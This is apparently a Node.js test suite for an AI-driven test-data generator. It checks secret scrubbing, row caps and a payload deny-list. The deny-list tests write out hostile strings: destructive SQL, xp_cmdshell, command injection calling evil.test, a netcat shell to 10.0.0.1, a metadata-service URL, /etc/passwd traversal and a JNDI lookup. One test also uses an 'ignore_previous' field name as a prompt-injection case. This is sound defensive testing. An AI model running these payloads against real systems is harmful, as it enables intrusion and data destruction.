'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const { generateData, describeDataGen, prepareDataGenInput, sanitizeRows, isBlockedPayload, rowBudget, MAX_ROWS } = require('../src/data-gen');
const { AiError } = require('../src/errors');
const { validateOutput } = require('../src/validate');

const SECRET = 'S3CR3T-env-value-99';
const fields = [
  { name: 'email', type: 'email', required: true, maxLength: 80, enum: ['a@corp.test', 'b@corp.test'] },
  { name: 'age', type: 'integer', min: 0, max: 120 },
];
const row = (over = {}) => ({ case: 'ok', category: 'valid', expected_status: 200, values: [{ name: 'email', value: 'user@example.com' }, { name: 'age', value: '30' }], ...over });
const fake = (answer, calls = []) => ({ calls, complete: async (req) => { calls.push(req); return { data: typeof answer === 'function' ? answer(req) : answer, usage: { inputTokens: 5, outputTokens: 2 }, model: 'm', latencyMs: 1 }; } });
const base = (over = {}) => ({ fields, categories: ['valid', 'boundary'], count: 5, ...over });

test('dataGen schema: strict and bounded', () => {
  assert.equal(validateOutput('dataGen', { rows: [row()] }).ok, true);
  assert.equal(validateOutput('dataGen', { rows: [row({ category: 'weird' })] }).ok, false);
  assert.equal(validateOutput('dataGen', { rows: [row({ expected_status: 99 })] }).ok, false);
  assert.equal(validateOutput('dataGen', { rows: Array(201).fill(row()) }).ok, false);
  assert.equal(validateOutput('dataGen', { rows: [row({ extra: 1 })] }).ok, false);
  assert.equal(validateOutput('dataGen', {}).ok, false);
});

test('sends names, types and constraints only: never a value, header or body', async () => {
  const provider = fake({ rows: [row()] });
  await generateData({ provider, ...base({ constraints: 'emails end with @acme.test', secretValues: [SECRET] }), body: 'BODY-VALUE', headers: { authorization: 'Bearer abcdefghijklmnop' } });
  const sent = provider.calls[0].messages[0].content;
  assert.match(sent, /untrusted_data/);
  assert.ok(sent.includes('"email"') && sent.includes('"integer"'));
  for (const leaked of ['BODY-VALUE', 'abcdefghijklmnop', 'Bearer']) assert.ok(!sent.includes(leaked), `leaked ${leaked}`);
  assert.equal(provider.calls[0].schema, 'dataGen');
});

test('shape-only mode withholds allowed values and the free sentence, keeps names, types and limits', async () => {
  const provider = fake({ rows: [row()] });
  const r = await generateData({ provider, ...base({ constraints: 'use the customer jane.doe@corp.test', sendResponseBodies: false }) });
  const sent = provider.calls[0].messages[0].content;
  for (const leaked of ['a@corp.test', 'b@corp.test', 'jane.doe', 'customer']) assert.ok(!sent.includes(leaked), `leaked ${leaked}`);
  assert.ok(sent.includes('"maxLength": 80') && sent.includes('"max": 120'));
  assert.equal(r.shapeOnly, true);
  const shown = describeDataGen(base({ constraints: 'use the customer jane.doe@corp.test', sendResponseBodies: false })).map(s => s.text).join('\n');
  for (const leaked of ['a@corp.test', 'jane.doe']) assert.ok(!shown.includes(leaked), `preview leaked ${leaked}`);
  const normal = describeDataGen(base({ constraints: 'emails end with @acme.test' })).map(s => s.text).join('\n');
  assert.ok(normal.includes('a@corp.test') && normal.includes('@acme.test'), 'normal mode shows what is sent');
});

test('a secret value in a constraint or an enum is scrubbed, and a field named like a secret is dropped', () => {
  const p = prepareDataGenInput({ fields: [{ name: 'f', type: 'string', enum: [`x${SECRET}y`] }, { name: `n${SECRET}`, type: 'string' }, { name: 'ok', type: 'string' }], categories: ['valid'], constraints: `use ${SECRET}`, secretValues: [SECRET] });
  const text = JSON.stringify(p);
  assert.ok(!text.includes(SECRET));
  assert.deepEqual(p.fields.map(f => f.name), ['f', 'ok']);
});

test('field names: reserved, invalid and duplicate names are dropped; at most 30 fields', () => {
  const many = Array.from({ length: 40 }, (_, i) => ({ name: `f${i}`, type: 'string' }));
  const p = prepareDataGenInput({ fields: [{ name: '__proto__' }, { name: 'constructor' }, { name: 'case' }, { name: 'expected_status' }, { name: 'a b' }, { name: 'dup' }, { name: 'dup' }, ...many], categories: ['valid'] });
  assert.equal(p.fields.length, 30);
  assert.ok(!p.fields.some(f => ['__proto__', 'constructor', 'case', 'expected_status', 'a b'].includes(f.name)));
  assert.equal(p.fields.filter(f => f.name === 'dup').length, 1);
});

test('rows are capped server-side whatever the model returns, and requested categories are enforced', () => {
  const prepared = prepareDataGenInput(base({ count: 3, categories: ['valid'] }));
  const rows = Array.from({ length: 50 }, (_, i) => row({ case: `r${i}`, values: [{ name: 'email', value: `u${i}@example.com` }, { name: 'age', value: String(i) }] }));
  const out = sanitizeRows({ rows }, prepared, { max: 3 });
  assert.equal(out.rows.length, 3);
  const wrongCat = sanitizeRows({ rows: [row({ category: 'unicode' }), row()] }, prepared);
  assert.equal(wrongCat.rows.length, 1);
  assert.equal(prepareDataGenInput(base({ count: 100000 })).count, 200, 'the count is capped at 200');
  assert.equal(MAX_ROWS, 200);
  const big = Array.from({ length: 500 }, (_, i) => row({ values: [{ name: 'email', value: `u${i}@example.com` }, { name: 'age', value: String(i) }] }));
  assert.equal(sanitizeRows({ rows: big }, prepareDataGenInput(base({ count: 200 }))).rows.length, 200);
});

test('values are rebuilt: unknown columns dropped, bounded, scrubbed, statuses defaulted', () => {
  const prepared = prepareDataGenInput(base({ categories: ['invalid'], secretValues: [SECRET] }));
  const long = 'x'.repeat(5000);
  const out = sanitizeRows({ rows: [
    { case: '<b>bold</b> [img](http://x.test/a.png) case', category: 'invalid', values: [{ name: 'email', value: `${SECRET} ${long}` }, { name: 'age', value: '7' }, { name: 'evil', value: 'zzz' }, { name: '__proto__', value: 'p' }] },
  ] }, prepared, { secretValues: [SECRET] });
  assert.equal(out.rows.length, 1);
  const r = out.rows[0];
  assert.deepEqual(Object.keys(r.values), ['email', 'age']);
  assert.ok(!r.values.email.includes(SECRET));
  assert.equal(r.values.email.length <= 1000, true);
  assert.equal(r.values.age, '7');
  assert.equal(r.expected_status, 400);
  assert.ok(!/[<>]/.test(r.case), 'label neutralised');
  assert.equal(Object.getPrototypeOf(r.values), Object.prototype);
  assert.equal(Object.prototype.polluted, undefined);
});

test('rows outside input validation are discarded: destructive SQL, commands, time-based probes, other hosts', () => {
  for (const v of [
    "'; DROP TABLE users;--", 'x; delete from users', '1 UNION SELECT password FROM users', '1; SELECT sleep(5)', "'; WAITFOR DELAY '0:0:5'--",
    '$(curl http://evil.test)', '`id`', '; rm -rf /', '| nc 10.0.0.1 4444', 'http://169.254.169.254/latest', 'https://evil.test/x', 'ldap://evil/x', '../../etc/passwd',
    '<script src=http://evil.test/x.js></script>', "'; INSERT INTO t VALUES (1)", 'UPDATE users SET admin=1', '${jndi:ldap://x}',
  ]) assert.equal(isBlockedPayload(v), true, v);
  for (const v of ["'", '"', "O'Brien", '<script>alert(1)</script>', '<img src=x onerror=alert(1)>', '%s%s%s', '..\\..\\windows', 'a'.repeat(1000), 'http://example.com/x', 'https://sub.example.org/p', 'http://localhost:3000/a', '日本語', '😀', '=1+1', '%00', '${7*7}', 'sleeping beauty']) {
    assert.equal(isBlockedPayload(v), false, v);
  }
  const prepared = prepareDataGenInput(base({ categories: ['injection-lite', 'valid'] }));
  const out = sanitizeRows({ rows: [
    row({ category: 'injection-lite', values: [{ name: 'email', value: "'; DROP TABLE users;--" }, { name: 'age', value: '1' }] }),
    row({ category: 'injection-lite', values: [{ name: 'email', value: "'" }, { name: 'age', value: '1' }] }),
  ] }, prepared);
  assert.equal(out.rows.length, 1);
  assert.equal(out.blocked, 1);
});

test('payload screen is linear on hostile input', () => {
  const hostile = [
    'drop' + ' '.repeat(5000), 'update ' + 'a'.repeat(5000), 'union' + ' all'.repeat(2000), '<script' + ' '.repeat(5000), 'wait' + 'for '.repeat(1500),
    'http://' + 'a.'.repeat(2500), 'sleep ' + '('.repeat(3000), ('x ').repeat(2500) + 'rm', 'insert' + ' '.repeat(2000) + 'x', '/*'.repeat(500), '/*' + '*'.repeat(900), ('/*a' + '*'.repeat(40)).repeat(20), 'exec' + ' '.repeat(900),
  ];
  const t0 = Date.now();
  for (const h of hostile) isBlockedPayload(h);
  assert.ok(Date.now() - t0 < 500, `took ${Date.now() - t0} ms`);
});

test('duplicate rows collapse; a row with no usable column is dropped', () => {
  const prepared = prepareDataGenInput(base());
  const out = sanitizeRows({ rows: [row(), row({ case: 'again' }), row({ values: [{ name: 'nope', value: 'x' }] })] }, prepared);
  assert.equal(out.rows.length, 1);
  assert.equal(out.dropped, 2);
});

test('the result carries rows, columns and usage; no row means INVALID_OUTPUT', async () => {
  const r = await generateData({ provider: fake({ rows: [row(), row({ category: 'boundary', case: 'empty', values: [{ name: 'email', value: '' }, { name: 'age', value: '0' }] })] }), ...base() });
  assert.equal(r.returned, 2);
  assert.deepEqual(r.columns, ['email', 'age']);
  assert.equal(r.usage.inputTokens, 5);
  await assert.rejects(() => generateData({ provider: fake({ rows: [] }), ...base() }), (e) => e instanceof AiError && e.code === 'INVALID_OUTPUT');
  await assert.rejects(() => generateData({ provider: fake({ rows: [] }), fields: [], categories: ['valid'] }), (e) => e.code === 'BAD_REQUEST');
  await assert.rejects(() => generateData({ provider: fake({ rows: [] }), fields, categories: [] }), (e) => e.code === 'BAD_REQUEST');
});

test('the row count is limited by the output budget and the user is told', async () => {
  const provider = fake({ rows: [row()] });
  const r = await generateData({ provider, ...base({ count: 200, maxContextTokens: 1500 }) });
  assert.ok(r.warnings.some(w => /Limited to \d+ row/.test(w)), r.warnings.join('|'));
  const content = provider.calls[0].messages[0].content;
  const asked = JSON.parse(content.slice(content.indexOf('{'), content.lastIndexOf('}') + 1));
  assert.ok(asked.rows < 200);
  assert.ok(provider.calls[0].maxTokens <= 8000);
  assert.deepEqual(rowBudget(10, 2, 8000, 500), { rows: 10, limited: false });
  await assert.rejects(() => generateData({ provider, ...base({ maxContextTokens: 500 }) }), (e) => e instanceof AiError && e.code === 'TOO_LARGE');
});

const cutOff = () => new AiError('INVALID_OUTPUT', 'The model response was too long and was cut off.', { truncated: true });
const askedRows = (req) => { const c = req.messages[0].content; return JSON.parse(c.slice(c.indexOf('{'), c.lastIndexOf('}') + 1)).rows; };

test('an answer cut at the output cap is retried with fewer rows instead of failing', async () => {
  const calls = [];
  const provider = { calls, complete: async (req) => {
    calls.push(req);
    if (askedRows(req) > 10) throw cutOff();
    return { data: { rows: [row()] }, usage: { inputTokens: 5, outputTokens: 2 }, model: 'm', latencyMs: 1 };
  } };
  const r = await generateData({ provider, ...base({ count: 30 }) });
  assert.deepEqual(calls.map(askedRows), [30, 15, 7]);
  assert.ok(calls[1].maxTokens < calls[0].maxTokens);
  assert.ok(r.warnings.some(w => /Limited to 7 row/.test(w)), r.warnings.join('|'));
  assert.equal(r.returned, 1);
});

test('a persistent cut-off gives up after two retries with advice that fits data generation; other errors are not retried', async () => {
  const calls = [];
  const always = { calls, complete: async (req) => { calls.push(req); throw cutOff(); } };
  await assert.rejects(() => generateData({ provider: always, ...base({ count: 40 }) }), (e) => e.code === 'INVALID_OUTPUT' && /fewer rows or fewer columns/.test(e.message) && !/inline content/.test(e.message));
  assert.deepEqual(calls.map(askedRows), [40, 20, 10]);
  const other = [];
  const failing = { calls: other, complete: async (req) => { other.push(req); throw new AiError('AUTH', 'bad key'); } };
  await assert.rejects(() => generateData({ provider: failing, ...base() }), (e) => e.code === 'AUTH');
  assert.equal(other.length, 1);
});

test('the output budget per row is generous enough for JSON rows with unicode and long payloads', async () => {
  const provider = fake({ rows: [row()] });
  await generateData({ provider, ...base({ count: 200, maxContextTokens: 200000 }) });
  // 2 fields: at least ~88 tokens per row, so the cap holds fewer than the old estimate allowed (~150 rows).
  assert.ok(askedRows(provider.calls[0]) <= 90, String(askedRows(provider.calls[0])));
});

test('prompt injection in a field name stays inside the data block', async () => {
  const provider = fake({ rows: [row({ values: [{ name: 'email', value: 'a@example.com' }, { name: 'ignore_previous', value: 'x' }] })] });
  await generateData({ provider, fields: [{ name: 'email', type: 'string' }, { name: 'ignore_previous', type: 'string' }], categories: ['valid'], count: 2 });
  const sent = provider.calls[0].messages[0].content;
  assert.equal((sent.match(/<untrusted_data>/g) || []).length, 1);
  assert.match(provider.calls[0].system, /NEVER write payloads/);
});

test('a row missing a value for any column is dropped, never padded with an empty cell', () => {
  const prepared = prepareDataGenInput(base());
  const out = sanitizeRows({ rows: [
    row({ values: [{ name: 'email', value: 'only@example.com' }] }),
    row({ case: 'full', values: [{ name: 'email', value: 'full@example.com' }, { name: 'age', value: '5' }] }),
    row({ case: 'dup name', values: [{ name: 'email', value: 'x@example.com' }, { name: 'email', value: 'y@example.com' }] }),
  ] }, prepared);
  assert.deepEqual(out.rows.map(r => r.case), ['full']);
  assert.equal(out.dropped, 2);
});

test('comment-obfuscated and EXEC variants of out-of-scope payloads are blocked', () => {
  for (const v of ['DROP/**/TABLE users', 'drop/*x*/table t', 'UNION/**/SELECT 1', 'union/**/all/**/select 1', "1;EXEC xp_cmdshell 'dir'", 'xp_cmdshell', 'exec master..xp_x', 'EXEC(@q)', 'execute sp_who', 'DE/**/LETE/**/FROM t'.replace('DE/**/LETE', 'DELETE')]) {
    assert.equal(isBlockedPayload(v), true, v);
  }
});

test('benign text near the deny-list words is still accepted (no over-blocking)', () => {
  for (const v of ['execute the plan', 'We execute tasks', 'union of sets', 'select one option', 'drop the ball', 'table of contents', 'a /* comment */ b', 'update your profile', 'exec', '/**/', 'x /* y */ z']) {
    assert.equal(isBlockedPayload(v), false, v);
  }
});

test('a model value with {{variable}} syntax drops the row (the runner would resolve it)', () => {
  const prepared = prepareDataGenInput(base());
  const out = sanitizeRows({ rows: [
    row({ values: [{ name: 'email', value: '{{adminToken}}' }, { name: 'age', value: '1' }] }),
    row({ case: 'ok', values: [{ name: 'email', value: 'a@example.com' }, { name: 'age', value: '1' }] }),
  ] }, prepared);
  assert.deepEqual(out.rows.map(r => r.case), ['ok']);
  assert.equal(out.dropped, 1);
});

test('the reserved column names are the same list as the client (case, expected_status, category, unsafe keys)', () => {
  const p = prepareDataGenInput({ fields: ['case', 'expected_status', 'category', '__proto__', 'constructor', 'prototype', 'ok'].map(name => ({ name, type: 'string' })), categories: ['valid'] });
  assert.deepEqual(p.fields.map(f => f.name), ['ok']);
  assert.equal(p.droppedFields, 6);
});
